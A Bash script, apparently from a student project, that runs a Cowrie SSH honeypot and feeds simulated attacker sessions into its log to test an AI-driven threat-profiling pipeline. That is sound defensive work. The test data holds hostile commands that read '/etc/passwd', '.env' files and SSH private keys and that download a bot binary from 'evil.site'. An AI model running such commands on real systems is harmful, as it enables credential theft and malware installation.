#!/bin/bash
set -euo pipefail

# Script demo tron bo Nhom 2 (Kich ban 2.1, 2.2, 2.3, 2.4) tren Raspberry Pi Edge Node.
# Su dung:
#   bash run_demo_group2.sh start
#   bash run_demo_group2.sh test-pipeline
#   bash run_demo_group2.sh test-fallback
#   bash run_demo_group2.sh status
#   bash run_demo_group2.sh stop

ACTION="${1:-status}"
HONEYPOT_DIR="${HONEYPOT_DIR:-$HOME/kltn/edge-telemetry/honeypot}"
COWRIE_LOG_DIR="${COWRIE_LOG_DIR:-$HONEYPOT_DIR/cowrie-logs}"
COWRIE_JSON="$COWRIE_LOG_DIR/cowrie.json"
PROCESSED_JSON="$COWRIE_LOG_DIR/processed_commands.json"
SHELL_RESP_JSONL="$COWRIE_LOG_DIR/ai_shell_responses.jsonl"
THREAT_DB="$HONEYPOT_DIR/threat_memory.db"
ENV_FILE="$HONEYPOT_DIR/.env"
CONTAINER_NAME="honeypot-cowrie"
BACKUP_ENV=""

ensure_dirs() {
    mkdir -p "$COWRIE_LOG_DIR"
    chmod 777 "$COWRIE_LOG_DIR"
    touch "$COWRIE_JSON" "$PROCESSED_JSON" "$SHELL_RESP_JSONL"
    chmod 666 "$COWRIE_JSON" "$PROCESSED_JSON" "$SHELL_RESP_JSONL"
}

cmd_start() {
    ensure_dirs
    echo "[1/3] Khoi chay container Cowrie ($CONTAINER_NAME) tren port 2222..."
    if sudo docker ps -a --format '{{.Names}}' | grep -qx "$CONTAINER_NAME"; then
        sudo docker rm -f "$CONTAINER_NAME" >/dev/null
    fi
    sudo docker run -d \
        --name "$CONTAINER_NAME" \
        --restart unless-stopped \
        -p 2222:2222 \
        -v "$COWRIE_LOG_DIR:/cowrie/cowrie-git/var/log/cowrie" \
        cowrie/cowrie:latest >/dev/null

    echo "[2/3] Khoi dong lai cowrie-proxy.service..."
    sudo systemctl restart cowrie-proxy
    sleep 7

    echo "[3/3] Kiem tra trang thai dich vu va container:"
    sudo docker ps --filter "name=$CONTAINER_NAME" --format "table {{.Names}}\t{{.Status}}\t{{.Ports}}"
    sudo systemctl is-active wazuh-agent suricata openvswitch-switch docker cowrie-proxy || true
    journalctl -u cowrie-proxy -n 8 --no-pager
}

cmd_test_pipeline() {
    ensure_dirs
    local before_lines
    before_lines=$(wc -l < "$PROCESSED_JSON" 2>/dev/null || echo 0)

    echo "[*] Bom kich ban 2.1 (Shell co ban), 2.2 (Tep moi nhu) va 2.3 (RAG) vao cowrie.json..."
    cat <<'EOF' >> "$COWRIE_JSON"
{"eventid":"cowrie.session.connect","session":"demo_2_1","src_ip":"10.81.23.50","timestamp":"2026-12-10T07:00:00Z"}
{"eventid":"cowrie.login.success","session":"demo_2_1","src_ip":"10.81.23.50","username":"root","password":"password123","timestamp":"2026-12-10T07:00:02Z"}
{"eventid":"cowrie.command.input","session":"demo_2_1","src_ip":"10.81.23.50","input":"uname -a && ls -la && pwd","timestamp":"2026-12-10T07:00:05Z"}
{"eventid":"cowrie.command.input","session":"demo_2_1","src_ip":"10.81.23.50","input":"cat /etc/passwd","timestamp":"2026-12-10T07:00:10Z"}
{"eventid":"cowrie.command.input","session":"demo_2_1","src_ip":"10.81.23.50","input":"cat /opt/app/.env && cat ~/.ssh/id_rsa","timestamp":"2026-12-10T07:00:15Z"}
{"eventid":"cowrie.session.closed","session":"demo_2_1","src_ip":"10.81.23.50","duration":18,"timestamp":"2026-12-10T07:00:20Z"}
{"eventid":"cowrie.session.connect","session":"demo_2_3_sameip","src_ip":"10.81.23.50","timestamp":"2026-12-10T07:01:00Z"}
{"eventid":"cowrie.command.input","session":"demo_2_3_sameip","src_ip":"10.81.23.50","input":"ls -la /opt/app && cat /opt/app/.env","timestamp":"2026-12-10T07:01:05Z"}
{"eventid":"cowrie.session.closed","session":"demo_2_3_sameip","src_ip":"10.81.23.50","duration":7,"timestamp":"2026-12-10T07:01:10Z"}
{"eventid":"cowrie.session.connect","session":"demo_2_3_newip","src_ip":"10.81.23.60","timestamp":"2026-12-10T07:02:00Z"}
{"eventid":"cowrie.command.input","session":"demo_2_3_newip","src_ip":"10.81.23.60","input":"cat /opt/app/.env && wget http://evil.site/bot.arm64 -O /tmp/b","timestamp":"2026-12-10T07:02:05Z"}
EOF

    echo "[*] Dang cho Claude API + SQLite RAG xu ly 11 su kien (~15-25 giay)..."
    local waited=0
    local after_lines="$before_lines"
    while [ "$waited" -lt 45 ]; do
        after_lines=$(wc -l < "$PROCESSED_JSON" 2>/dev/null || echo 0)
        if [ $((after_lines - before_lines)) -ge 11 ]; then
            break
        fi
        sleep 2
        waited=$((waited + 2))
    done

    echo "=== KET QUA processed_commands.json (cac dong moi nhat) ==="
    tail -n $((after_lines - before_lines > 0 ? after_lines - before_lines : 10)) "$PROCESSED_JSON" | jq .

    echo "=== PHAN HOI SHELL MO PHONG (ai_shell_responses.jsonl) ==="
    tail -n 5 "$SHELL_RESP_JSONL" | jq .

    if [ -f "$THREAT_DB" ]; then
        echo "=== BANG attacker_profiles TRONG SQLite ($THREAT_DB) ==="
        sqlite3 -header -column "$THREAT_DB" \
            "SELECT src_ip, total_sessions, total_commands, highest_risk_score, known_techniques, planted_decoys FROM attacker_profiles;"
    fi
}

cmd_test_fallback() {
    ensure_dirs
    if [ ! -f "$ENV_FILE" ]; then
        echo "[!] Khong tim thay $ENV_FILE"
        exit 1
    fi

    BACKUP_ENV=$(mktemp)
    cp "$ENV_FILE" "$BACKUP_ENV"

    restore_env() {
        if [ -n "${BACKUP_ENV:-}" ] && [ -f "$BACKUP_ENV" ]; then
            cp "$BACKUP_ENV" "$ENV_FILE"
            chmod 600 "$ENV_FILE"
            rm -f "$BACKUP_ENV"
            sudo systemctl restart cowrie-proxy >/dev/null 2>&1 || true
            echo "[+] Da khoi phuc $ENV_FILE goc va restart cowrie-proxy."
        fi
    }
    trap restore_env EXIT

    echo "[1/3] Tam thay ANTHROPIC_API_KEY khong hop le de mo phong loi API (Kich ban 2.4)..."
    sed -i 's/^ANTHROPIC_API_KEY=.*/ANTHROPIC_API_KEY=sk-ant-invalid-fallback-test/' "$ENV_FILE"
    sudo systemctl restart cowrie-proxy
    sleep 7

    echo "[2/3] Gui lenh test vao cowrie.json..."
    echo '{"eventid":"cowrie.command.input","session":"demo_2_4","src_ip":"10.81.23.77","input":"id && whoami","timestamp":"2026-12-10T07:05:00Z"}' >> "$COWRIE_JSON"
    sleep 4

    echo "[3/3] Kiem tra ban ghi fallback va trang thai service (phai van la active):"
    tail -n 1 "$PROCESSED_JSON" | jq .
    echo "Service cowrie-proxy status: $(sudo systemctl is-active cowrie-proxy)"
}

cmd_status() {
    echo "=== DICH VU HE THONG ==="
    for svc in wazuh-agent suricata openvswitch-switch docker cowrie-proxy; do
        printf "  %-20s : %s\n" "$svc" "$(sudo systemctl is-active "$svc" 2>/dev/null || echo inactive)"
    done

    echo "=== CONTAINER COWRIE ==="
    sudo docker ps -a --filter "name=$CONTAINER_NAME" --format "  {{.Names}} | {{.Status}} | {{.Ports}}"

    echo "=== THONG KE LOG ==="
    for f in "$COWRIE_JSON" "$PROCESSED_JSON" "$SHELL_RESP_JSONL"; do
        if [ -f "$f" ]; then
            printf "  %-48s : %s dong\n" "$f" "$(wc -l < "$f")"
        else
            printf "  %-48s : chua ton tai\n" "$f"
        fi
    done

    if [ -f "$THREAT_DB" ]; then
        echo "=== THREAT MEMORY SQLITE ==="
        sqlite3 -header -column "$THREAT_DB" \
            "SELECT src_ip, total_sessions, total_commands, highest_risk_score, known_techniques FROM attacker_profiles;"
    fi
}

cmd_stop() {
    if sudo docker ps -a --format '{{.Names}}' | grep -qx "$CONTAINER_NAME"; then
        sudo docker rm -f "$CONTAINER_NAME" >/dev/null
        echo "[+] Da dung va xoa container $CONTAINER_NAME (san sang cho Terraform dong tu Server)."
    else
        echo "[*] Container $CONTAINER_NAME khong ton tai."
    fi
}

case "$ACTION" in
    start)         cmd_start ;;
    test-pipeline) cmd_test_pipeline ;;
    test-fallback) cmd_test_fallback ;;
    status)        cmd_status ;;
    stop)          cmd_stop ;;
    *)
        echo "Cu phap: bash $0 {start|test-pipeline|test-fallback|status|stop}"
        exit 1
        ;;
esac
